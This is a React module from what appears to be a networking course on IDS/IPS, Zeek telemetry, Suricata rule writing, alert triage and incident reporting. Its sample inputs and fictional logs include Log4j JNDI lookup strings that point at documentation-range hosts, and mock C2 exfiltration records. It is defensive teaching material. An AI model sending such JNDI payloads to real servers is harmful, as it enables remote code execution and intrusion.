import useModuleContent from "../hooks/useModuleContent";
import ModuleLoadingSkeleton from "./ModuleLoadingSkeleton";
import ModuleErrorState from "./ModuleErrorState";
import React, { useState, useMemo } from "react";
import { useNavigate } from "react-router-dom";
import {
  Shield,
  ShieldAlert,
  ShieldCheck,
  AlertTriangle,
  Lock,
  Terminal,
  Activity,
  ArrowRight,
  ArrowLeft,
  RefreshCw,
  Play,
  Sliders,
  CheckCircle2,
  Copy,
  Check,
  FileText,
  HelpCircle,
  Network,
  Layers,
  Server,
  Globe,
  Cpu,
  Radio,
  Eye,
  Zap,
  Flame,
  Bug,
  Key,
  Database,
  Search,
  Filter,
  BarChart2,
  Bell,
  Clock,
  ListFilter,
  CheckSquare,
} from "lucide-react";
import ModuleNav from "./ModuleNav";
import { NetPhase2Supplement } from "./NetworkPhase2Widgets";

const PHASE2_MOD_20_DATA = {"kicker":"Module 20 • Verified Evidence","title":"Alerts are hypotheses to validate","blocks":[{"type":"p","text":"An IDS observes and alerts; a configured inline IPS can enforce a prevention decision. An alert is not equivalent to a confirmed compromise, and a missing alert is not proof of safety. The sensor placement, encrypted traffic visibility, packet drops, timestamp alignment, parser support, event coverage and labeling assumptions all affect detection. Combine passive network events, endpoint/service logs and approved context rather than collecting unnecessary private payloads."},{"type":"h3","text":"Worked detection evaluation"},{"type":"p","text":"In a labeled teaching set of 1,000 examples: true positives (TP) 36, false positives (FP) 9, false negatives (FN) 4, true negatives (TN) 951. Precision = TP / (TP+FP) = 36/45 = **80%**. Recall = TP / (TP+FN) = 36/40 = **90%**. False-positive rate = FP/(FP+TN) = 9/960 = **0.9375%**. Accuracy = (TP+TN)/1000 = 98.7%, which looks high even though missed positives remain. In low base-rate environments many benign events can generate alerts. A detector also needs time-to-detection, actionability, false negative impact and data coverage measures."},{"type":"p","text":"Run `python3 lab/network_workbench.py detection` to verify the formulas. This numerical example is a model, not performance evidence for Suricata, Zeek or any vendor. Undefined metrics (zero denominator) should be represented as unavailable rather than 0% without qualification."},{"type":"h3","text":"Correlation exercise"},{"type":"p","text":"Use the fictional CSV `captures/triage-events.csv` and `python3 lab/incident_review.py`. Identify three expected denied flows, one web health timeout and one upstream timeout. A well-written alert triage note states rule condition, timestamp, packet/flow or application evidence where authorized, impacted asset, confidence, alternative explanations and next approved step. Do not mark expected policy tests as actual incidents by default."}],"visuals":[{"src":"/networks-content/assets/net20-detection.svg","alt":"Confusion matrix TP36 FP9 FN4 TN951; precision80%, recall90%, false-positive rate0.9375%.","width":1200,"height":600,"badge":"Original teaching diagram (illustrative model)","caption":"Detection quality beyond accuracy — Original vector teaching diagram; declared illustrative models or decoded synthetic capture, not a hardware measurement or external screenshot."},{"src":"/networks-content/assets/terminal-detection.svg","alt":"Teaching model yields precision 0.8 recall 0.9 false-positive rate .009375.","width":1200,"height":330,"badge":"Verified local output transcript (not UI screenshot)","caption":"Detection metric reference output — Rendered compact transcript or selected output from actual local execution of supplied models/decoder/loopback; see qa outputs; not a UI screenshot."}],"downloads":[{"href":"/networks-content/captures/network-learner-lab.zip","label":"network-learner-lab.zip"},{"href":"/networks-content/captures/triage-events.csv","label":"triage-events.csv"},{"href":"/networks-content/lab/incident_review.py","label":"incident_review.py"},{"href":"/networks-content/lab/network_workbench.py","label":"network_workbench.py"}],"downloadNote":"Unzip network-learner-lab.zip and run Python 3 standard-library commands from its extracted root.","qa":[{"label":"Practice","question":"Detector A has higher recall but many more false positives. Is it always better?","answer":"No. Compare the cost of missed incidents, alert-handling capacity, precision, time to detect and population differences."},{"label":"Interview","question":"Why should incident time sources be synchronized?","answer":"Cross-sensor correlation and causal ordering rely on consistent timestamps; document clock offset and ingestion delay. Timing alone doesn't prove causation."}],"references":[{"label":"Zeek documentation","href":"https://docs.zeek.org/"},{"label":"Suricata documentation","href":"https://docs.suricata.io/"},{"label":"NIST SP 800-61 Rev. 3","href":"https://csrc.nist.gov/pubs/sp/800/61/r3/final"}]};


export default function NetworkIdsIpsSoc() {
  const { data: moduleData, loading, error, reload } = useModuleContent("computer-networks", "ids-ips-soc");
  const navigate = useNavigate();

  // Active navigation tab: curriculum | simulators | lab | quiz | audit
  const [activeTab, setActiveTab] = useState("curriculum");

  // Lab checklist state (0/9)
  const [checkedItems, setCheckedItems] = useState({});
  const toggleCheck = (idx) => {
    setCheckedItems((prev) => ({ ...prev, [idx]: !prev[idx] }));
  };

  // Clipboard copy helper
  const [copiedKey, setCopiedKey] = useState(null);
  const handleCopy = (text, key) => {
    navigator.clipboard.writeText(text);
    setCopiedKey(key);
    setTimeout(() => setCopiedKey(null), 2000);
  };

  // ==========================================
  // SIMULATOR 1: Inline IPS vs. Passive IDS Interception Sandbox
  // ==========================================
  const [sensorDeployment, setSensorDeployment] = useState("passive"); // passive | inline
  const [bypassMode, setBypassMode] = useState("normal"); // normal | fail-open | fail-closed
  const [trafficPayload, setTrafficPayload] = useState("clean-web"); // clean-web | port-scan | log4j | sqli
  const [simRunResult, setSimRunResult] = useState(null);

  const runInterceptionSimulation = () => {
    const isMalicious = trafficPayload === "log4j" || trafficPayload === "sqli";
    const isSuspicious = trafficPayload === "port-scan";

    if (sensorDeployment === "passive") {
      // Passive TAP/SPAN: Traffic ALWAYS reaches destination; IDS produces alert if malicious
      setSimRunResult({
        deployment: "Passive IDS (SPAN / Mirror Port)",
        trafficStatus: "Delivered to Destination Server",
        trafficColor: "emerald",
        sensorAction: isMalicious || isSuspicious ? "ALERT GENERATED (eve.json)" : "PASS (No Match)",
        alertColor: isMalicious ? "rose" : isSuspicious ? "amber" : "stone",
        explanation: isMalicious
          ? "CRITICAL: Malicious payload was delivered to the protected web server! Passive IDS logged an alert in eve.json, but could not block the packet because it only inspects an out-of-band mirrored copy."
          : isSuspicious
          ? "WARNING: Port scan probe reached destination. Passive IDS generated a threshold notice."
          : "Clean traffic delivered normally. Passive IDS logged standard connection telemetry.",
        rawEvent: isMalicious
          ? `{"timestamp":"2026-10-15T14:22:01.402Z","event_type":"alert","src_ip":"198.51.100.45","src_port":44120,"dest_ip":"10.0.1.10","dest_port":80,"proto":"TCP","alert":{"action":"allowed","gid":1,"signature_id":2034001,"rev":1,"signature":"ET EXPLOIT Apache Log4j RCE Attempt (CVE-2021-44228)","category":"Attempted Administrator Privilege Gain","severity":1}}`
          : null,
      });
    } else {
      // Inline IPS
      if (bypassMode === "fail-open") {
        setSimRunResult({
          deployment: "Inline IPS (Fail-Open Bypass Active)",
          trafficStatus: "Delivered (Bypassed Inspection)",
          trafficColor: "amber",
          sensorAction: "BYPASS (Zero Inspection)",
          alertColor: "amber",
          explanation:
            "HARDWARE BYPASS ACTIVE: The inline sensor relay is open (due to simulated system maintenance or overload). All traffic traversed the copper bypass uninspected. Exploits reach destination to guarantee link availability.",
          rawEvent: null,
        });
      } else if (bypassMode === "fail-closed") {
        setSimRunResult({
          deployment: "Inline IPS (Fail-Closed Relay Active)",
          trafficStatus: "DROPPED ALL (Link Severed)",
          trafficColor: "rose",
          sensorAction: "PHYSICAL DISCONNECT",
          alertColor: "rose",
          explanation:
            "FAIL-CLOSED ENGAGED: The inline sensor encountered a kernel panic and opened all relays. All traffic (both clean and malicious) is completely dropped. Security preserved, but service is offline.",
          rawEvent: null,
        });
      } else {
        // Normal inline inspection
        if (isMalicious) {
          setSimRunResult({
            deployment: "Inline IPS (Active Protection)",
            trafficStatus: "PACKET DROPPED BY IPS ENGINE",
            trafficColor: "rose",
            sensorAction: "DROP & REJECT (Rule SID 2034001)",
            alertColor: "emerald",
            explanation:
              "PREVENTION SUCCESS: Inline IPS evaluated protocol decoding and matched signature before forwarding. The exploit packet was dropped in the hardware buffer; the destination server never received the attack payload.",
            rawEvent: `{"timestamp":"2026-10-15T14:22:01.402Z","event_type":"alert","src_ip":"198.51.100.45","src_port":44120,"dest_ip":"10.0.1.10","dest_port":80,"proto":"TCP","alert":{"action":"blocked","gid":1,"signature_id":2034001,"rev":1,"signature":"ET EXPLOIT Apache Log4j RCE Attempt (CVE-2021-44228)","category":"Attempted Administrator Privilege Gain","severity":1}}`,
          });
        } else if (isSuspicious) {
          setSimRunResult({
            deployment: "Inline IPS (Active Protection)",
            trafficStatus: "Connection Reset (TCP RST Sent)",
            trafficColor: "amber",
            sensorAction: "REJECT (Threshold Exceeded)",
            alertColor: "amber",
            explanation:
              "RECONNAISSANCE MITIGATED: Inline IPS detected unauthorized port scanning rate limit violation and transmitted bidirectional TCP RST packets, aborting the scanner.",
            rawEvent: null,
          });
        } else {
          setSimRunResult({
            deployment: "Inline IPS (Active Protection)",
            trafficStatus: "Forwarded to Server Cleanly",
            trafficColor: "emerald",
            sensorAction: "PASS (Clean Flow)",
            alertColor: "stone",
            explanation:
              "Clean traffic inspected at sub-millisecond line rate and passed transparently to the backend application.",
            rawEvent: null,
          });
        }
      }
    }
  };

  // ==========================================
  // SIMULATOR 2: Suricata & Snort 3 Rule Builder & Regex Matcher
  // ==========================================
  const [ruleAction, setRuleAction] = useState("alert"); // alert | drop | pass
  const [ruleProto, setRuleProto] = useState("http"); // http | tcp | dns
  const [ruleContent, setRuleContent] = useState("jndi:ldap");
  const [ruleNocase, setRuleNocase] = useState(true);
  const [ruleMsg, setRuleMsg] = useState("EXPLOIT Apache Log4j JNDI Lookup Attempt");
  const [ruleSid, setRuleSid] = useState(1000001);
  const [testPayloadText, setTestPayloadText] = useState("${jndi:ldap://198.51.100.99:1389/Exploit}");

  const ruleCode = useMemo(() => {
    return `${ruleAction} ${ruleProto} $EXTERNAL_NET any -> $HOME_NET any ( msg:"${ruleMsg}"; flow:to_server,established; content:"${ruleContent}";${
      ruleNocase ? " nocase;" : ""
    } classtype:attempted-admin; sid:${ruleSid}; rev:1; )`;
  }, [ruleAction, ruleProto, ruleMsg, ruleContent, ruleNocase, ruleSid]);

  const ruleMatchEvaluation = useMemo(() => {
    if (!ruleContent.trim()) return { matched: false, reason: "Content condition empty" };
    const haystack = ruleNocase ? testPayloadText.toLowerCase() : testPayloadText;
    const needle = ruleNocase ? ruleContent.toLowerCase() : ruleContent;
    const isMatch = haystack.includes(needle);

    return {
      matched: isMatch,
      actionTaken: isMatch ? (ruleAction === "drop" ? "PACKET BLOCKED (DROP)" : "ALERT GENERATED") : "NO MATCH (TRAFFIC PASSED)",
      color: isMatch ? (ruleAction === "drop" ? "rose" : "amber") : "stone",
      reason: isMatch
        ? `Fast-pattern match found substring "${ruleContent}" in payload stream.`
        : `Substring "${ruleContent}" not found in current test payload.`,
    };
  }, [ruleAction, ruleContent, ruleNocase, testPayloadText]);

  // ==========================================
  // SIMULATOR 3: Zeek Network Telemetry & Multi-Log Correlation Pivot
  // ==========================================
  const [zeekFilterUid, setZeekFilterUid] = useState("ALL"); // ALL | C6p0m21xZf9 | Cy8kP34bRt2 | Cw1nL88aQq9

  const zeekConnRecords = [
    {
      uid: "C6p0m21xZf9",
      ts: "14:15:02.110",
      orig_h: "10.0.1.45",
      orig_p: 52140,
      resp_h: "198.51.100.88",
      resp_p: 80,
      proto: "tcp",
      service: "http",
      duration: "0.24",
      orig_bytes: 480,
      resp_bytes: 1840,
      conn_state: "SF", // Normal SYN-FIN
      note: "Initial Exploit Staging Request",
    },
    {
      uid: "Cy8kP34bRt2",
      ts: "14:15:08.450",
      orig_h: "10.0.1.45",
      orig_p: 52144,
      resp_h: "203.0.113.15",
      resp_p: 53,
      proto: "udp",
      service: "dns",
      duration: "0.02",
      orig_bytes: 68,
      resp_bytes: 184,
      conn_state: "SF",
      note: "DNS Lookup for C2 Hostname",
    },
    {
      uid: "Cw1nL88aQq9",
      ts: "14:15:10.002",
      orig_h: "10.0.1.45",
      orig_p: 52150,
      resp_h: "198.51.100.99",
      resp_p: 4444,
      proto: "tcp",
      service: "unknown",
      duration: "1840.12",
      orig_bytes: 14200000,
      resp_bytes: 84000,
      conn_state: "SF",
      note: "LONG DURATION C2 EXFILTRATION CHANNEL (14.2 MB OUTBOUND)",
    },
  ];

  const zeekDnsRecords = [
    {
      uid: "Cy8kP34bRt2",
      ts: "14:15:08.450",
      query: "c2-exfil-node04.attacker-network.net",
      qtype_name: "A",
      answers: "198.51.100.99",
      rcode_name: "NOERROR",
    },
  ];

  const zeekHttpRecords = [
    {
      uid: "C6p0m21xZf9",
      ts: "14:15:02.120",
      method: "POST",
      host: "api.company.internal",
      uri: "/v1/auth/login",
      status_code: 200,
      user_agent: "curl/7.68.0",
      request_body_snippet: '{"user":"admin","token":"${jndi:ldap://198.51.100.88/a}"}',
    },
  ];

  const filteredConn = useMemo(() => {
    if (zeekFilterUid === "ALL") return zeekConnRecords;
    return zeekConnRecords.filter((r) => r.uid === zeekFilterUid);
  }, [zeekFilterUid]);

  const filteredDns = useMemo(() => {
    if (zeekFilterUid === "ALL") return zeekDnsRecords;
    return zeekDnsRecords.filter((r) => r.uid === zeekFilterUid);
  }, [zeekFilterUid]);

  const filteredHttp = useMemo(() => {
    if (zeekFilterUid === "ALL") return zeekHttpRecords;
    return zeekHttpRecords.filter((r) => r.uid === zeekFilterUid);
  }, [zeekFilterUid]);

  // ==========================================
  // SIMULATOR 4: SIEM Alert Triage & Incident Escalation Engine
  // ==========================================
  const [triageAlerts, setTriageAlerts] = useState([
    {
      id: "AL-101",
      title: "Suricata: SSH Brute Force Rate Limit Triggered",
      src: "198.51.100.12",
      dst: "10.0.1.5 (Public Bastion)",
      assetTier: "Tier 1: Critical Ingress",
      severity: "High",
      confidence: "High (50 failed auths in 30s)",
      status: "Unreviewed",
      disposition: null,
    },
    {
      id: "AL-102",
      title: "Zeek: High Volume Outbound TLS to Dynamic DNS Host",
      src: "10.0.5.88 (Executive Laptop)",
      dst: "203.0.113.200 (duckdns.org)",
      assetTier: "Tier 2: Sensitive Endpoint",
      severity: "Critical",
      confidence: "Medium (1.8 GB outbound session)",
      status: "Unreviewed",
      disposition: null,
    },
    {
      id: "AL-103",
      title: "Snort: Internal Vulnerability Scanner Probing SQL Ports",
      src: "10.0.99.10 (SecOps Scanner)",
      dst: "10.0.2.0/24 (Database Cluster)",
      assetTier: "Tier 1: Primary Database",
      severity: "High",
      confidence: "High (Known Scanner MAC)",
      status: "Unreviewed",
      disposition: null,
    },
  ]);

  const handleTriageAction = (alertId, actionName) => {
    setTriageAlerts((prev) =>
      prev.map((al) => {
        if (al.id === alertId) {
          return {
            ...al,
            status: "Resolved",
            disposition: actionName,
          };
        }
        return al;
      })
    );
  };

  const resetTriageQueue = () => {
    setTriageAlerts((prev) =>
      prev.map((al) => ({
        ...al,
        status: "Unreviewed",
        disposition: null,
      }))
    );
  };

  // ==========================================
  // SIMULATOR 5: Detection Quality & Confusion Matrix Calculator
  // ==========================================
  const [maliciousEvents, setMaliciousEvents] = useState(100);
  const [benignEvents, setBenignEvents] = useState(2000);
  const [detectionSensitivity, setDetectionSensitivity] = useState(85); // 0-100%

  const qualityMetrics = useMemo(() => {
    // As sensitivity rises: Recall increases, but False Positives also rise
    const recallFraction = detectionSensitivity / 100;
    const tp = Math.round(maliciousEvents * recallFraction);
    const fn = maliciousEvents - tp;

    // False positive rate grows non-linearly with sensitivity
    const fprRate = Math.pow(detectionSensitivity / 100, 3) * 0.05;
    const fp = Math.round(benignEvents * fprRate);
    const tn = benignEvents - fp;

    const precision = tp + fp > 0 ? (tp / (tp + fp)) * 100 : 0;
    const recall = tp + fn > 0 ? (tp / (tp + fn)) * 100 : 0;
    const fpr = fp + tn > 0 ? (fp / (fp + tn)) * 100 : 0;
    const f1 = precision + recall > 0 ? (2 * (precision * recall)) / (precision + recall) : 0;

    const dailyAlertVolume = tp + fp;
    let fatigueStatus = "Manageable (High Quality)";
    let fatigueColor = "emerald";

    if (dailyAlertVolume > 150) {
      fatigueStatus = "CRITICAL FATIGUE: High risk of missed incidents due to alert overload!";
      fatigueColor = "rose";
    } else if (dailyAlertVolume > 50) {
      fatigueStatus = "Moderate Burden: Rule tuning recommended.";
      fatigueColor = "amber";
    }

    return {
      tp,
      fp,
      fn,
      tn,
      precision: precision.toFixed(1),
      recall: recall.toFixed(1),
      fpr: fpr.toFixed(2),
      f1: f1.toFixed(1),
      dailyAlertVolume,
      fatigueStatus,
      fatigueColor,
    };
  }, [maliciousEvents, benignEvents, detectionSensitivity]);

  // ==========================================
  // QUIZ STATE (10 Questions)
  // ==========================================
  const [quizAnswers, setQuizAnswers] = useState({});
  const [quizSubmitted, setQuizSubmitted] = useState(false);

  const quizQuestions = moduleData?.quiz || [];

  const handleQuizSelect = (qId, optionIdx) => {
    if (quizSubmitted) return;
    setQuizAnswers((prev) => ({ ...prev, [qId]: optionIdx }));
  };

  const calculateScore = () => {
    let score = 0;
    quizQuestions.forEach((q) => {
      if (quizAnswers[q.id] === q.correct) score++;
    });
    return score;
  };

  const resetQuiz = () => {
    setQuizAnswers({});
    setQuizSubmitted(false);
  };

  // Copyable Markdown Deliverable Template
  const socIncidentReport = `# SOC INCIDENT ASSESSMENT & DETECTION ENGINEERING AUDIT
**Case Reference:** SOC-IR-2026-PCAP-105
**Lead Security Analyst:** Senior SOC Analyst & Detection Engineer
**Incident Classification:** Severity-1 Unauthorized Lateral Movement & Command-and-Control (C2)
**Date / Time (UTC):** 2026-10-15 14:30:00 UTC
**Investigation Scope:** Corporate Campus DMZ & Workstation Subnet (VLAN 10, 10.0.1.0/24)

---

## 1. EXECUTIVE SUMMARY
On 2026-10-15 at 14:15 UTC, the Security Operations Center (SOC) detected high-confidence alerts from Suricata sensor NSM-01 matching Apache Log4j RCE exploitation attempts against internal web service **10.0.1.10**. Cross-log correlation in Zeek telemetry confirmed that following the exploit request, workstation **10.0.1.45** resolved dynamic DNS domain \`c2-exfil-node04.attacker-network.net\` and initiated an unauthorized, 30-minute persistent outbound TCP channel on port 4444 (14.2 MB exfiltrated).

Immediate host isolation was executed via switchport 802.1X quarantine. Eradication and forensic memory acquisition are ongoing.

---

## 2. SURICATA DETECTION RULES VALIDATION

### Custom Detection Rule 1 (Exploit Detection)
\`\`\`suricata
alert http $EXTERNAL_NET any -> $HOME_NET any (
    msg:"ET EXPLOIT Apache Log4j JNDI Lookup Ingress (CVE-2021-44228)";
    flow:established,to_server;
    content:"jndi:ldap"; nocase;
    classtype:attempted-admin;
    sid:1000021; rev:1;
)
\`\`\`
- **Test Result:** Successfully matched on test PCAP frame #142 (Payload: \`POST /v1/auth/login\`).
- **False Positive Test:** Executed against 10,000 benign baseline web requests; 0 false alarms.

### Custom Detection Rule 2 (C2 Callback Detection)
\`\`\`suricata
alert tcp $HOME_NET any -> $EXTERNAL_NET 4444 (
    msg:"MALWARE Suspicious Outbound Interactive Shell Port 4444";
    flow:established,to_server;
    threshold:type limit, track by_src, count 1, seconds 300;
    classtype:trojan-activity;
    sid:1000022; rev:1;
)
\`\`\`
- **Test Result:** Alerted on Zeek connection UID \`Cw1nL88aQq9\`.

---

## 3. ZEEK TELEMETRY & MULTI-SOURCE TIMELINE RECONSTRUCTION

| Timestamp (UTC) | Source Sensor | Event Record Details | Analytical Finding |
| :--- | :--- | :--- | :--- |
| **14:15:02.120** | Zeek http.log | UID: \`C6p0m21xZf9\` \| 10.0.1.45 -> 198.51.100.88:80 \| POST /v1/auth/login | Ingress payload contained JNDI LDAP string. |
| **14:15:08.450** | Zeek dns.log | UID: \`Cy8kP34bRt2\` \| Query: \`c2-exfil-node04.attacker-network.net\` -> \`198.51.100.99\` | Compromised endpoint queried external dynamic DNS. |
| **14:15:10.002** | Zeek conn.log | UID: \`Cw1nL88aQq9\` \| 10.0.1.45:52150 -> 198.51.100.99:4444 \| Duration: 1840s | Outbound TCP established (\`SF\`); 14.2 MB transmitted. |
| **14:16:30.000** | SIEM Ingestion | Correlated AL-101 and AL-102 into P1 Incident Ticket | Analyst assigned; containment protocol initiated. |

---

## 4. DETECTION QUALITY & CONFUSION MATRIX METRICS

- **Dataset Evaluated:** 100 Malicious Test Samples, 2,000 Benign Baseline Samples.
- **True Positives (TP):** 92
- **False Positives (FP):** 8
- **False Negatives (FN):** 8
- **True Negatives (TN):** 1,992
- **Precision:** 92.0% (\`TP / (TP + FP)\`)
- **Recall:** 92.0% (\`TP / (TP + FN)\`)
- **False Positive Rate (FPR):** 0.40% (\`FP / (FP + TN)\`)
- **F1-Score:** 92.0%

---

## 5. INCIDENT CONTAINMENT & SRE REMEDIATION ACTIONS
1. **Network Containment:** Endpoint 10.0.1.45 isolated to Quarantine VLAN 999 via Cisco ISE CoA (Change of Authorization).
2. **Perimeter Firewall Shun:** Destination IP \`198.51.100.99\` and domain \`*.attacker-network.net\` blocked on edge Palo Alto firewalls.
3. **Log4j Patch Deployment:** Vulnerable server 10.0.1.10 upgraded to Log4j 2.17.1; JVM parameter \`-Dlog4j2.formatMsgNoLookups=true\` enforced.
4. **Post-Incident Review:** Scheduled for 2026-10-18 to evaluate SIEM rule threshold tuning.
`;

    if (loading) {
    return <ModuleLoadingSkeleton track="networks" currentModuleId="ids-ips-soc" />;
  }

  if (error || !moduleData) {
    return <ModuleErrorState track="networks" currentModuleId="ids-ips-soc" error={error} onRetry={reload} />;
  }
return (
    <div className="min-h-screen bg-[#FAFAFA] text-[#111111] font-sans">
      
      <div className="max-w-6xl mx-auto px-4 sm:px-6 lg:px-8 py-8">
        <ModuleNav
        track="networks"
        currentModuleId="ids-ips-soc"
      />

        {/* Breadcrumb Header */}
        <div className="flex items-center gap-2 text-xs font-mono text-[#555555] mb-4">
          <span>COMPUTER NETWORKS &amp; INTERNET ENGINEERING</span>
          <span>/</span>
          <span>MODULE 20</span>
          <span>/</span>
          <span className="text-[#C2410C] font-bold">IDS/IPS, SOC MONITORING &amp; INCIDENT RESPONSE</span>
        </div>

        {/* Title Card */}
        <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5] mb-8">
          <div className="flex flex-wrap items-center justify-between gap-4 mb-4">
            <div className="flex items-center gap-2">
              <span className="px-3 py-1 rounded-full text-xs font-bold bg-rose-100 text-rose-800 border border-rose-200 flex items-center gap-1.5">
                <ShieldAlert size={14} />
                Security Operations &amp; Threat Detection
              </span>
              <span className="px-3 py-1 rounded-full text-xs font-bold bg-[#F4F4F5] text-[#C2410C] border border-[#E5E5E5]">
                Suricata · Snort 3 · Zeek · SIEM
              </span>
              <span className="px-3 py-1 rounded-full text-xs font-bold bg-[#F4F4F5] text-[#555555] border border-[#E5E5E5]">
                NIST SP 800-61 Rev 3
              </span>
            </div>
            <div className="flex items-center gap-3 text-xs font-mono text-[#555555]">
              <span>Level: Intermediate to Advanced</span>
            </div>
          </div>

          <h1 className="text-3xl sm:text-4xl font-extrabold text-[#111111] tracking-tight mb-3">
            IDS/IPS, SOC Monitoring and Incident Response
          </h1>
          <p className="text-[#555555] text-base sm:text-lg leading-relaxed max-w-4xl">
            Modern network defense is not just about blocking suspicious traffic. Security operations teams must collect rich wire-level telemetry, author testable detection signatures, reconstruct connection flows using Zeek, correlate multi-source indicators of compromise (IoCs), triage alerts without operational fatigue, and execute defensible incident response runbooks.
          </p>

          {/* Navigation Tabs */}
          <div className="flex flex-wrap items-center gap-2 mt-6 pt-6 border-t border-[#E5E5E5]">
            <button
              onClick={() => setActiveTab("curriculum")}
              className={`flex items-center gap-2 px-4 py-2 rounded-xl text-xs font-bold transition cursor-pointer ${
                activeTab === "curriculum"
                  ? "bg-[#111111] text-white"
                  : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
              }`}
            >
              <FileText size={15} />
              <span>1. Complete Curriculum (20.1–20.10)</span>
            </button>
            <button
              onClick={() => setActiveTab("simulators")}
              className={`flex items-center gap-2 px-4 py-2 rounded-xl text-xs font-bold transition cursor-pointer ${
                activeTab === "simulators"
                  ? "bg-[#111111] text-white"
                  : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
              }`}
            >
              <Activity size={15} />
              <span>2. Interactive Sandboxes (5 Engines)</span>
            </button>
            <button
              onClick={() => setActiveTab("lab")}
              className={`flex items-center gap-2 px-4 py-2 rounded-xl text-xs font-bold transition cursor-pointer ${
                activeTab === "lab"
                  ? "bg-[#111111] text-white"
                  : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
              }`}
            >
              <Terminal size={15} />
              <span>3. Hands-On Lab 20.1 (Checklist 0/9)</span>
            </button>
            <button
              onClick={() => setActiveTab("quiz")}
              className={`flex items-center gap-2 px-4 py-2 rounded-xl text-xs font-bold transition cursor-pointer ${
                activeTab === "quiz"
                  ? "bg-[#111111] text-white"
                  : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
              }`}
            >
              <HelpCircle size={15} />
              <span>4. Knowledge Check (10 Questions)</span>
            </button>
            <button
              onClick={() => setActiveTab("audit")}
              className={`flex items-center gap-2 px-4 py-2 rounded-xl text-xs font-bold transition cursor-pointer ${
                activeTab === "audit"
                  ? "bg-[#111111] text-white"
                  : "bg-[#F4F4F5] text-[#555555] hover:bg-[#E5E5E5]"
              }`}
            >
              <ShieldCheck size={15} />
              <span>5. SRE Incident Assessment Deliverable</span>
            </button>
          </div>
        </div>

        {/* TAB 1: CURRICULUM */}
        {activeTab === "curriculum" && (
          <div className="space-y-8">
            {/* 20.1 IDS vs IPS */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.1
                </span>
                <span className="text-xs font-semibold text-[#555555]">Architectural Topologies</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.1 IDS vs. IPS: Architectural Topologies and Failure Modes
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                An <strong>Intrusion Detection System (IDS)</strong> and an <strong>Intrusion Prevention System (IPS)</strong> can run the exact same underlying detection engine (e.g. Suricata or Snort 3). What distinguishes them is their <em>physical and logical network placement</em> and the configured rule actions:
              </p>

              <div className="grid grid-cols-1 md:grid-cols-2 gap-5 my-6">
                <div className="p-5 rounded-xl border border-[#E5E5E5] bg-[#FAFAFA]">
                  <div className="flex items-center justify-between mb-2">
                    <h4 className="font-bold text-[#111111] text-sm">Pattern A: Passive IDS (Out-of-Band)</h4>
                    <span className="text-[10px] font-mono bg-[#F4F4F5] text-[#111111] px-2 py-0.5 rounded font-bold">TAP / SPAN</span>
                  </div>
                  <p className="text-xs text-[#555555] leading-relaxed mb-3">
                    The sensor connects to a switch SPAN (mirror) port or optical network TAP. It analyzes a <em>duplicate copy</em> of live traffic.
                  </p>
                  <ul className="text-xs text-[#555555] space-y-1.5 list-disc pl-4">
                    <li><strong>Advantage:</strong> Zero latency added to live production flows. A sensor crash or buffer overload never interrupts traffic.</li>
                    <li><strong>Limitation:</strong> Cannot block packets in-flight. At best, it can emit a reactive TCP RST packet (often arriving after the exploit payload has executed).</li>
                  </ul>
                </div>

                <div className="p-5 rounded-xl border border-[#E5E5E5] bg-[#FAFAFA]">
                  <div className="flex items-center justify-between mb-2">
                    <h4 className="font-bold text-[#111111] text-sm">Pattern B: Inline IPS (Bump-in-the-Wire)</h4>
                    <span className="text-[10px] font-mono bg-rose-100 text-rose-800 px-2 py-0.5 rounded font-bold">Inline Bridge</span>
                  </div>
                  <p className="text-xs text-[#555555] leading-relaxed mb-3">
                    The device sits directly in the forwarding path between routers and core switches. Packets physically enter one NIC and exit another.
                  </p>
                  <ul className="text-xs text-[#555555] space-y-1.5 list-disc pl-4">
                    <li><strong>Advantage:</strong> Can evaluate rules and execute <code>drop</code> or <code>reject</code> actions, dropping the exploit packet before it reaches the target server.</li>
                    <li><strong>Main Operational Risk:</strong> False positive rules block legitimate customer traffic. Sensor hardware failure severs the link unless protected by an optical/copper hardware bypass switch (Fail-Open vs Fail-Closed).</li>
                  </ul>
                </div>
              </div>

              <div className="overflow-x-auto my-4">
                <table className="w-full text-xs text-left border border-[#E5E5E5] rounded-xl overflow-hidden">
                  <thead className="bg-[#F4F4F5] text-[#111111] font-mono">
                    <tr>
                      <th className="p-3">Feature</th>
                      <th className="p-3">Passive IDS</th>
                      <th className="p-3">Inline IPS</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-[#E5E5E5] text-[#555555]">
                    <tr>
                      <td className="p-3 font-semibold">Primary Purpose</td>
                      <td className="p-3">Detect, record telemetry, and alert</td>
                      <td className="p-3">Detect and actively prevent / drop</td>
                    </tr>
                    <tr>
                      <td className="p-3 font-semibold">Network Placement</td>
                      <td className="p-3">Out-of-band switch mirror or TAP</td>
                      <td className="p-3">Inline forwarding path (bump-in-the-wire)</td>
                    </tr>
                    <tr>
                      <td className="p-3 font-semibold">Traffic Blocking</td>
                      <td className="p-3">Not possible inline (reactive RST only)</td>
                      <td className="p-3 font-bold text-emerald-700">Direct hardware packet drop</td>
                    </tr>
                    <tr>
                      <td className="p-3 font-semibold">Primary Failure Risk</td>
                      <td className="p-3">Alert overload &amp; missed attacks</td>
                      <td className="p-3 font-bold text-rose-700">False positives causing production service outages</td>
                    </tr>
                  </tbody>
                </table>
              </div>
            </div>

            {/* 20.2 Detection Strategies */}
            <div className="bg-white rounded-xl p-6 sm:p-8 border border-[#E5E5E5]">
              <div className="flex items-center gap-2 mb-3">
                <span className="text-xs font-mono font-bold text-[#C2410C] bg-[#F4F4F5] px-2.5 py-1 rounded-md border border-[#E5E5E5]">
                  SECTION 20.2
                </span>
                <span className="text-xs font-semibold text-[#555555]">Detection Science</span>
              </div>
              <h2 className="text-2xl font-bold text-[#111111] mb-4">
                20.2 Detection Strategies: Signature, Anomaly, Behavior, and Policy
              </h2>
              <p className="text-[#555555] leading-relaxed mb-4">
                A resilient threat detection architecture does not rely on a single mechanism. High-performing SOCs blend four complementary detection strategies:
